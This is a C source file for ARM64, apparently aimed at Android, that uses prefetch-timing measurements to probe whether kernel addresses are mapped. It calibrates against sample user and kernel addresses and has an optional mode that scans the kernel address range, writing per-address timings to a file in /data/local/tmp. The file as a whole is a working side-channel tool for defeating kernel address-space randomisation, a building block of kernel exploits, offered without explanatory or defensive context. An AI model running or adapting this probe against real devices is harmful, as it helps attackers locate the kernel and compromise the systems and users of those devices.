#define _GNU_SOURCE
#include <stdio.h>
#include <stdint.h>
#include <stdlib.h>
#include <string.h>
#include <sys/mman.h>
#include <sched.h>

static inline uint64_t tick(void){ uint64_t v; __asm__ volatile("mrs %0, cntvct_el0":"=r"(v)); return v; }
static inline void prfm(uint64_t a){ __asm__ volatile("prfm pldl1keep, [%0]"::"r"(a)); }
static int REPS = 128;
static int probe(uint64_t a){ uint64_t t0=tick(); for(int i=0;i<REPS;i++) prfm(a); uint64_t t1=tick(); return (int)(t1-t0); }

int main(int argc, char **argv){
    cpu_set_t cs; CPU_ZERO(&cs); CPU_SET(0,&cs); sched_setaffinity(0,sizeof(cs),&cs);
    uint64_t user = (uint64_t)mmap(0,4096,PROT_READ|PROT_WRITE,MAP_PRIVATE|MAP_ANONYMOUS,-1,0);
    *(volatile char*)user = 1;
    uint64_t unm_user = 0x400000000000ULL;
    uint64_t kern_unm = 0xffffff8000000000ULL;
    uint64_t kern_unm2 = 0xffffff9000000000ULL;
    if (argc > 2) { kern_unm = strtoull(argv[1],0,0); kern_unm2 = strtoull(argv[2],0,0); }
    if (argc > 3) REPS = atoi(argv[3]);
    /* calibration: print 50 samples for 5 addresses */
    uint64_t addrs[5] = { user, unm_user, kern_unm, kern_unm2, 0xffffff8008080000ULL };
    const char *names[5] = {"user_mapped","user_unmapped","kern_a","kern_b","kern_default"};
    printf("REPS=%d cntfrq/NOTE ticks=520ns\n", REPS);
    for (int k=0;k<5;k++){
        int mn=1<<30, mx=0, sum=0;
        for (int i=0;i<50;i++){ int t=probe(addrs[k]); if(t<mn)mn=t; if(t>mx)mx=t; sum+=t; }
        printf("cal %-14s %016llx min=%d avg=%d max=%d\n", names[k], (unsigned long long)addrs[k], mn, sum/50, mx);
    }
    if (argc > 4 && strcmp(argv[4], "scan") == 0) {
        uint64_t lo = 0xffffff8000000000ULL, hi = 0xffffffa000000000ULL, step = 0x200000ULL;
        size_t n = (hi-lo)/step;
        int *best = malloc(sizeof(int)*n);
        for (size_t i=0;i<n;i++) best[i]=1<<30;
        int PASSES = argc>5?atoi(argv[5]):2;
        for (int p=0;p<PASSES;p++){
            /* reference interleaved */
            int refsum=0;
            for (size_t i=0;i<n;i++){
                int t = probe(lo+i*step);
                if (t<best[i]) best[i]=t;
                if ((i & 255)==0) refsum += probe(user);
            }
            fprintf(stderr,"pass %d done refavg=%d\n", p, refsum/(int)(n/256+1));
        }
        FILE *f=fopen("/data/local/tmp/s1x_raw.txt","w");
        for (size_t i=0;i<n;i++) fprintf(f,"%llx %d\n",(unsigned long long)(lo+i*step), best[i]);
        fclose(f);
        printf("scan done n=%zu\n", n);
    }
    return 0;
}
